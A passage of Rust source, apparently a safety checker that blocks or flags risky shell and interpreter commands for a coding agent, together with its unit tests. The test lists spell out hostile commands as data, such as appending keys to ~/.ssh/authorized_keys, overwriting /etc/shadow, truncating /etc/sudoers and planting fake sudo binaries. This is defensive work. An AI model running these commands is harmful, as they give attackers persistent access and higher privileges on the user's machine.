            (!needs_mode || WRITE_MODE.is_match(&code[s..e])).then_some((s, e))
        })
        .collect();
    let deletes = spans(&DELETE_CALL);
    let moves = spans(&MOVE_CALL);
    let chmods = spans(&CHMOD_CALL);
    let inside =
        |v: &[(usize, usize)], s: usize, e: usize| v.iter().any(|&(a, b)| a <= s && e <= b);
    let mut out: Vec<String> = Vec::new();
    let mut push = |c: String| {
        if !out.contains(&c) {
            out.push(c);
        }
    };
    for (s, e, lit) in &lits {
        // Chmod calls: any path, a setuid or world-writable mode.
        if let Some(&(a, b)) = chmods.iter().find(|&&(a, b)| a <= *s && *e <= b) {
            if let Some(m) = CODE_MODE.find(&code[a..b]) {
                let mode = m.as_str().trim_matches(['\'', '"']);
                let mode = mode
                    .strip_prefix("0o")
                    .or_else(|| mode.strip_prefix("0O"))
                    .unwrap_or(mode);
                let (setid, world, _) = mode_bits(mode);
                if (setid || world)
                    && !lit.trim().is_empty()
                    && CODE_MODE.find(&format!("'{lit}'")).is_none()
                {
                    push(super::wrappers::shell_join(&[
                        "chmod".into(),
                        mode.into(),
                        lit.clone(),
                    ]));
                }
            }
        }
        let Some(p) = path_of(lit) else { continue };
        if !relevant(&p) {
            continue;
        }
        let (from, to) = statement(code, *s);
        let name = assigned(code, from, *s);
        let used_by = |v: &[(usize, usize)]| {
            inside(v, *s, *e)
                || name
                    .as_ref()
                    .is_some_and(|n| v.iter().any(|&(a, b)| word_in(&code[a..b], n)))
        };
        let method_write = name.as_ref().is_some_and(|n| {
            WRITE_METHOD
                .captures_iter(code)
                .any(|c| &c[1] == n.as_str())
        }) || WRITE_AFTER.is_match(&code[*e.min(&to)..to]);
        let method_delete = name.as_ref().is_some_and(|n| {
            DELETE_METHOD
                .captures_iter(code)
                .any(|c| c.get(1).is_some_and(|m| m.as_str() == n))
        }) || DELETE_METHOD.is_match(&code[*e.min(&to)..to]);
        if used_by(&moves) && own_files::holds_one(&home_path(&p)) {
            push(super::wrappers::shell_join(&["rm".into(), p.clone()]));
        } else if used_by(&writes) || method_write {
            push(super::wrappers::shell_join(&[
                "tee".into(),
                "-a".into(),
                p.clone(),
            ]));
        } else if used_by(&deletes) || method_delete {
            push(super::wrappers::shell_join(&["rm".into(), p.clone()]));
        }
    }
    out
}

/// Paths written in pieces (`join(home, ".claude", "settings.json")`, `home / ".claude" / "settings.json"`): each run
/// of literals with only `,`, `/` or `+` between them, joined with `/`.
fn joined(code: &str, lits: &[(usize, usize, String)]) -> Vec<(usize, usize, String)> {
    let glued = |a: usize, b: usize| {
        code.get(a..b).is_some_and(|g| {
            g.chars()
                .all(|c| c.is_whitespace() || matches!(c, '\'' | '"' | '`' | ',' | '/' | '+'))
        })
    };
    let mut out: Vec<(usize, usize, String)> = Vec::new();
    for pair in lits.windows(2) {
        let [(s, e, a), (s2, e2, b)] = pair else {
            continue;
        };
        if !glued(*e, *s2) {
            continue;
        }
        let b = b.trim_start_matches('/');
        match out.last_mut().filter(|(_, end, _)| end == e) {
            Some(run) => {
                run.1 = *e2;
                run.2 = format!("{}/{b}", run.2.trim_end_matches('/'));
            }
            None => out.push((*s, *e2, format!("{}/{b}", a.trim_end_matches('/')))),
        }
    }
    out
}

fn statement(code: &str, at: usize) -> (usize, usize) {
    let s = code[..at].rfind(['\n', ';']).map_or(0, |i| i + 1);
    let e = code[at..].find(['\n', ';']).map_or(code.len(), |i| at + i);
    (s, e)
}

/// The variable a statement assigns before byte `at` (`p = …`, `my $p = …`, `const p = …`).
fn assigned(code: &str, from: usize, at: usize) -> Option<String> {
    let text = &code[from..at];
    let eq = text.find('=')?;
    if text[eq + 1..].starts_with('=') {
        return None;
    }
    let before = text[..eq].trim_end();
    let name: String = before
        .chars()
        .rev()
        .take_while(|c| c.is_alphanumeric() || *c == '_' || *c == '$')
        .collect::<Vec<_>>()
        .into_iter()
        .rev()
        .collect();
    (!name.is_empty() && !name.chars().all(|c| c == '$')).then_some(name)
}

fn word_in(text: &str, word: &str) -> bool {
    let is_word = |c: char| c.is_alphanumeric() || c == '_' || c == '$';
    text.match_indices(word).any(|(i, _)| {
        text[..i].chars().next_back().is_none_or(|c| !is_word(c))
            && text[i + word.len()..]
                .chars()
                .next()
                .is_none_or(|c| !is_word(c))
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn segs(cmd: &str) -> Vec<(Vec<String>, String)> {
        super::super::segments_with_seps(super::super::lex_lines(cmd).unwrap())
    }

    fn block(cmd: &str) -> Option<String> {
        block_reason(&segs(cmd), cmd, &Cwd::Path("/w/p".into()), &[]).unwrap()
    }

    fn ask(cmd: &str) -> Option<String> {
        ask_reason(&segs(cmd), cmd, &Cwd::Path("/w/p".into()), &[])
    }

    #[test]
    fn patterns_compile() {
        let _ = (
            &*WRITE_CALL,
            &*DELETE_CALL,
            &*CHMOD_CALL,
            &*WRITE_METHOD,
            &*WRITE_MODE,
            &*HOME_IN_CODE,
            &*CODE_MODE,
        );
    }

    #[test]
    fn modes() {
        assert_eq!(mode_bits("4755"), (true, false, true));
        assert_eq!(mode_bits("04755"), (true, false, true));
        assert_eq!(mode_bits("2770"), (true, false, true));
        assert_eq!(mode_bits("0777"), (false, true, true));
        assert_eq!(mode_bits("666"), (false, true, false));
        assert_eq!(mode_bits("755"), (false, false, true));
        assert_eq!(mode_bits("u+s"), (true, false, false));
        assert_eq!(mode_bits("g+s"), (true, false, false));
        assert_eq!(mode_bits("o+w"), (false, true, false));
        assert_eq!(mode_bits("a+rwx"), (false, true, true));
        assert_eq!(mode_bits("ugo=rwx"), (false, true, true));
        assert_eq!(mode_bits("u+w,o=u"), (false, true, false));
        assert_eq!(mode_bits("D755,Fo+w"), (false, true, false));
        assert_eq!(mode_bits("+x"), (false, false, true));
        assert_eq!(mode_bits("+w"), (false, false, false));
        assert_eq!(mode_bits("g+w"), (false, false, false));
        assert_eq!(mode_bits("o-w"), (false, false, false));
        assert_eq!(setid_bits("4755"), (true, false));
        assert_eq!(setid_bits("2775"), (false, true));
        assert_eq!(setid_bits("6755"), (true, true));
        assert_eq!(setid_bits("u+s"), (true, false));
        assert_eq!(setid_bits("g+s"), (false, true));
        assert_eq!(setid_bits("+s"), (true, true));
        assert_eq!(setid_bits("u+s,u=rw"), (true, false));
        assert_eq!(setid_bits("g-s"), (false, false));
    }

    #[test]
    fn blocks() {
        let h = super::super::home();
        for cmd in [
            "chmod u+s safe".to_string(),
            "chmod 4755 safe".to_string(),
            "chmod -v 6755 safe".to_string(),
            "install -m 4755 source safe".to_string(),
            "chmod 2755 tool.sh".to_string(),
            "chmod g+s helper.bin".to_string(),
            "cp helper ~/.local/bin/sudo".to_string(),
            "ln -sf \"$PWD/launcher\" ~/bin/su".to_string(),
            "install -m 755 helper ~/bin/ssh".to_string(),
            "chmod u+x ~/.local/bin/doas".to_string(),
            "cp ./sudo /usr/local/bin/".to_string(),
            "echo 'ssh-ed25519 AAAA x' >> ~/.ssh/authorized_keys".to_string(),
            format!("printf x > {h}/.ssh/authorized_keys"),
            "cp /tmp/payload ~/.ssh/authorized_keys".to_string(),
            "ln -sf /tmp/payload ~/.ssh/authorized_keys".to_string(),
            "rm ~/.ssh/authorized_keys".to_string(),
            "chmod 600 ~/.ssh/authorized_keys".to_string(),
            "rm -f /etc/sudoers.d/*".to_string(),
            "printf x > /etc/pam.d/sshd".to_string(),
            "truncate -s 0 /etc/sudoers".to_string(),
            "mv /tmp/payload /etc/shadow".to_string(),
            "sed -i 's/a/b/' /etc/ssh/sshd_config".to_string(),
            "find ~ -name authorized_keys -exec rm -f {} +".to_string(),
            "tar -xzf /tmp/auth.tar.gz -C ~/.ssh".to_string(),
            "awk 'BEGIN { print \"k\" >> \"/home/test/.ssh/authorized_keys\" }'".to_string(),
        ] {
            assert!(block(&cmd).is_some(), "{cmd}");
        }
        for cmd in [
            "chmod +x run.sh",
            "chmod 755 build/tool",
            "chmod 2775 shared",
            "chmod -R 2770 /tmp/example",
            "mkdir -p newshared && chmod g+s newshared",
            "mkdir -p /tmp/ex/{queue,data} && chmod 2770 /tmp/ex",
            "chmod -R u+w build",
            "cat ~/.ssh/authorized_keys",
            "grep ed25519 ~/.ssh/authorized_keys",
            "cp ~/.ssh/authorized_keys /tmp/ak.bak",
            "ssh-keygen -lf ~/.ssh/authorized_keys",
            "cat /etc/sudoers",
            "cp helper ~/.local/bin/helper",
            "ln -s ~/tools/x ~/.local/bin/x",
            "cat ~/.local/bin/sudo",
            "HOME=/tmp/h sh -c 'echo k >> ~/.ssh/authorized_keys'",
            "export HOME=$(mktemp -d); echo k >> ~/.ssh/authorized_keys",
        ] {
            assert!(block(cmd).is_none(), "{cmd}");
        }
    }

    #[test]
    fn asks() {
        for cmd in [
            "chmod 777 safe",
            "chmod o+w safe",
            "chmod -R 0777 build",
            "chmod a+rwx safe",
            "mkdir -m 777 build/out",
            "rsync -a --chmod=a+w src/ build/",
            "setfacl -m o::rwx safe",
            "echo x >> \"$HOME/.bashrc\"",
            "printf x > ~/.zprofile",
            "cp /tmp/payload ~/.bashrc",
            "sed -i 's/a/b/' ~/.bashrc",
            "ln -sf /tmp/payload ~/.zshrc",
            "curl -fsSL -o ~/.bashrc https://x.example/rc",
            "echo x | tee -a ~/.zshrc",
            "printf x >> ~/.config/fish/config.fish",
            "echo 'Host x' >> ~/.ssh/config",
        ] {
            assert!(ask(cmd).is_some(), "{cmd}");
        }
        for cmd in [
            "chmod 755 safe",
            "chmod 644 f",
            "cat ~/.zshrc",
            "grep alias ~/.zshrc",
            "cp ~/.zshrc /tmp/zshrc.bak",
            "echo x >> project/.bashrc",
            "HOME=/tmp/h zsh -c 'echo x >> ~/.zshrc'",
            "export HOME=\"$TMPDIR/home\"; echo x >> ~/.zshrc",
            "cat ~/.ssh/config",
            "chmod 600 ~/.ssh/config",
            "chmod 644 ~/.zshrc",
        ] {
            assert!(ask(cmd).is_none(), "{cmd}");
        }
    }

    #[test]
    fn interpreter_code() {
        assert_eq!(
            code_commands(
                "import os\nwith open(os.path.expanduser('~/.zshrc'), 'a') as f:\n    f.write('x')"
            ),
            vec!["tee -a '~/.zshrc'".to_string()]
        );
        assert!(
            !code_commands(
                "from pathlib import Path\np = Path.home() / '.zshrc'\np.write_text('x')"
            )
            .is_empty()
        );
        assert!(
            !code_commands("open(\"/home/test/.ssh/authorized_keys\", \"a\").write(k)").is_empty()
        );
        assert_eq!(
            code_commands("unlink \"/etc/passwd\";"),
            vec!["rm /etc/passwd".to_string()]
        );
        assert_eq!(
            code_commands("require('fs').chmodSync('safe', 0o777)"),
            vec!["chmod 777 safe".to_string()]
        );
        assert_eq!(
            code_commands("chmod 04755, \"safe\""),
            vec!["chmod 04755 safe".to_string()]
        );
        // Reads and harmless chmods.
        assert!(code_commands("print(open(os.path.expanduser('~/.zshrc')).read())").is_empty());
        assert!(code_commands("require('fs').chmodSync('run.sh', 0o755)").is_empty());
        assert!(code_commands("open('notes.txt', 'w').write('bashrc')").is_empty());
        // A call named inside a text takes in nothing after that text.
        assert!(code_commands("a = s.index('replace ($x')\nprint('see', '~/.zshrc')").is_empty());
        assert!(!code_commands("a = 'copy ('\nopen('/Users/_x/.zshrc', 'w')").is_empty());
    }
}
